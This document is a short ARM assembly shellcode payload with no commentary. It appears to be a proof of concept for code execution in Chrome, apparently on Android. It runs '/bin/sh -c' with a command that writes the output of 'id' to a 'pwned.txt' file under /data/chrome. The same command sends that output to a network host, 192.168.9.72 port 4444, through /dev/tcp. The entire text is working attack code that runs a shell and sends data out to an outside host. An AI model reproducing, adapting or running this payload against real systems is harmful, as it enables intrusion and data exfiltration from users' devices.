.arm
.syntax unified
.global _start
_start:
    ldr r0, =sh_path
    adr r1, argv
    mov r2, #0
    mov r7, #11
    svc #0
    mov r7, #1
    svc #0
.balign 4
sh_path:
    .asciz "/bin/sh"
dash_c:
    .asciz "-c"
cmd:
    .asciz "id > /data/chrome/pwned.txt; id > /dev/tcp/192.168.9.72/4444"
.balign 4
argv:
    .word sh_path
    .word dash_c
    .word cmd
    .word 0
